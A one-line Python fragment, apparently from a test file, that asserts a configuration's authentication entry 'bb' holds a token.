    assert config.auth["bb"].token
